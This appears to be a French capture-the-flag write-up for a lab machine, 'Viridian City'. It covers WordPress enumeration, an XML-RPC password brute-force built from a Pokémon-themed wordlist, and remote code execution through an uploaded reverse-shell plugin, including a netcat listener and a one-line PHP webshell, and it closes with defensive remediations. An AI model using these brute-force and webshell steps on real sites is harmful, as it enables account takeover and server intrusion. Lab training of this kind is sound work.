# Viridian City

- **Catégorie :** cracking
- **Difficulté :** medium (1494 pts)
- **Cible :** `10.10.0.11` (viridian_city, hostname `viridian_city`)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

> Thème : *Viridian City* (Jadielle), la ville éternellement verte de Kanto, sur le
> fond du générique Pokémon *« The Very Best »* (« I wanna be the very best… »).

---

## Résumé de la chaîne d'exploitation

```
Scan Nmap  →  SSH + Apache/WordPress 7.0 (site "The road to viridian city")
  └─> énumération WordPress (wpscan)  →  1 seul user : ash
        └─> page /about-viridian  →  indice : mdp = nom d'espèce Pokémon (minuscule) + 2 chiffres
              └─> wordlist ciblée (Pokémon Gen 1 × 00-99)  →  brute-force xmlrpc
                    └─> ash / kakuna67
                          └─> login wp-admin  →  upload d'un plugin reverse shell  →  www-data
                                └─> /home/ash/user.txt lisible directement  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Énumération WordPress (`wpscan` : users, plugins, thèmes, config)
- Analyse du contenu du site → indice sur la **convention de mots de passe**
- **Génération de wordlist ciblée** (nom d'espèce Pokémon + suffixe numérique)
- **Brute-force d'authentification WordPress via XML-RPC** (`wpscan`)
- Post-exploitation WordPress admin → **RCE via upload de plugin** (webshell / reverse shell)
- Stabilisation de shell (`script`/`pty`) et recherche du flag

## Outils utilisés

`nmap`, `wpscan`, `curl`, `jq`, `cewl`, `python3`, `nc`, plugin *Reverse-Shell-WordPress-Plugin*

---

## 1. Reconnaissance - scan Nmap

```bash
nmap -sC -sV -p- -T4 10.10.0.11
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.68 ((Debian))
|_http-generator: WordPress 7.0
|_http-title: The road to viridian city
```

**Analyse :** deux services (SSH, HTTP). Le port 80 sert un **WordPress** sur le thème
Viridian City. La « version 7.0 » n'existe pas dans la vraie vie (dernière stable en
6.x) → décor CTF, on ne s'y fie pas. Ajout du vhost dans `/etc/hosts` :

```
10.10.0.11   viridiancity.epi
```

---

## 2. Énumération WordPress (wpscan)

```bash
wpscan --url http://viridiancity.epi/ --enumerate u,ap,at,tt,cb,dbe --plugins-detection aggressive
```

Points notables :
- **XML-RPC activé** (`/xmlrpc.php`) → surface de brute-force rapide
- **Directory listing** activé sur `/wp-content/uploads/`
- Thème actif : `twentytwentyfour`
- **Un seul utilisateur : `ash`** (via l'API REST `wp-json/wp/v2/users`)

Le dossier `uploads/2026/07/` contient des sprites Pokémon (Caterpie #010, Pidgey #016,
Rattata #019) + `viridian.png` / `logov2.png`. Vérification stégano (`exiftool`, `strings`,
`zsteg -a`) → **rien d'exploitable** (fausse piste, ce sont de vraies illustrations).

---

## 3. L'indice décisif - page *about-viridian*

```bash
curl -s "http://viridiancity.epi/index.php/about-viridian/" | sed 's/<[^>]*>//g' | grep -viE '^\s*$'
```

> *« …usernames are paired with passwords that follow the official Viridian convention:
> the password is the Pokemon's species name written entirely in lowercase, followed
> immediately by two digits. »*

**Convention de mot de passe révélée :** `nom_espèce_pokémon_minuscule` + **2 chiffres**
(ex. `pikachu42`). Inutile de brute-forcer avec `rockyou` (échec confirmé) → on **génère
exactement ce format**.

---

## 4. Cracking - brute-force ciblé du compte `ash`

Les tentatives génériques échouent (rockyou, cewl, noms Pokémon bruts). On applique la
convention à la **Génération 1 (Kanto)**, cohérente avec le thème :

```bash
# 151 espèces de Kanto (Gen 1) depuis PokéAPI, noms en minuscules, triés
curl -s "https://pokeapi.co/api/v2/generation/1" | jq -r '.pokemon_species[].name' | sort > gen1.txt
# on ne garde que les noms d'un seul mot (vire nidoran-f, mr-mime, etc.)
grep -E '^[a-z]+$' gen1.txt > gen1_clean.txt

# nom + 2 chiffres (00-99) → wordlist finale
python3 -c "print('\n'.join(f'{s}{i:02d}' for s in open('gen1_clean.txt').read().split() for i in range(100)))" > pw_gen1.txt

# brute-force via XML-RPC (threads bas : plus de threads faisaient crasher le serveur)
wpscan --url http://viridiancity.epi/ --usernames ash --passwords pw_gen1.txt --max-threads 5
```

```
[SUCCESS] - ash / kakuna67

[!] Valid Combinations Found:
 | Username: ash, Password: kakuna67
```

**Identifiants trouvés : `ash / kakuna67`** (Kakuna #014, présent dans la Forêt de Jade
menant à Viridian). Le mot de passe **n'est pas réutilisé sur SSH** (`ssh ash@…` refusé) →
on passe par l'admin WordPress.

---

## 5. Post-exploitation - RCE via WordPress admin

Connexion à `http://viridiancity.epi/wp-admin` avec `ash / kakuna67`. Un compte admin
WordPress permet l'exécution de code arbitraire (édition de thème/plugin). Ici, upload
d'un **plugin contenant un reverse shell** (*Plugins → Add New → Upload Plugin*), puis
activation :

```bash
# Sur l'attaquant :
nc -lvnp 4444
```

> Alternative fiable si l'éditeur de thème « block theme » ne montre pas `functions.php` :
> zipper un mini-plugin webshell (`<?php if(isset($_GET['cmd'])) system($_GET['cmd']);`),
> l'uploader, puis l'appeler directement via son URL `wp-content/plugins/…`.

Callback obtenu :

```bash
id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Stabilisation du shell :

```bash
script -qc /bin/bash /dev/null
# (ou : python3 -c 'import pty;pty.spawn("/bin/bash")')
```

---

## 6. Récupération du flag

```bash
find / -name user.txt 2>/dev/null
# /home/ash/user.txt
ls -la /home/ash/
# user.txt  viridian.jpg
cat /home/ash/user.txt
```

```
EPI{********}
```

Le flag est **lisible directement par `www-data`** (pas de pivot nécessaire vers `ash`).

🏁 **Challenge validé (user).**

> Note : un fichier `viridian.jpg` traîne dans `/home/ash/` - potentiel indice pour la
> suite (`root.txt`).

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais divulguer la politique de mots de passe** en clair sur une page publique :
  ici, révéler le format « espèce Pokémon + 2 chiffres » réduit l'espace de recherche de
  plusieurs milliards à ~15 000 combinaisons → brute-force trivial.
- **Politique de mots de passe robuste** : mots de passe longs, aléatoires, non
  déductibles d'un thème/contexte ; interdire les schémas prévisibles.
- **Désactiver XML-RPC** (`xmlrpc.php`) s'il n'est pas utilisé : c'est un canal de
  brute-force efficace (et de pingback DoS/SSRF).
- **Limiter les tentatives de connexion** (plugin type *Limit Login Attempts*, fail2ban)
  et **surveiller** les authentifications échouées.
- **Ne pas exposer l'énumération des utilisateurs** (API REST `wp-json/wp/v2/users`,
  auteurs) : masquer les logins réduit la surface d'attaque.
- **Désactiver le directory listing** d'Apache (`Options -Indexes`) sur `wp-content/uploads`.
- **Restreindre les capacités des comptes admin WordPress** : l'édition de
  thèmes/plugins depuis l'interface (`DISALLOW_FILE_EDIT`, `DISALLOW_FILE_MODS`) permet
  une RCE immédiate dès qu'un compte admin est compromis.
- **Cloisonner le service web** : `www-data` ne devrait pas pouvoir lire les fichiers
  personnels des utilisateurs (`/home/ash/user.txt`).
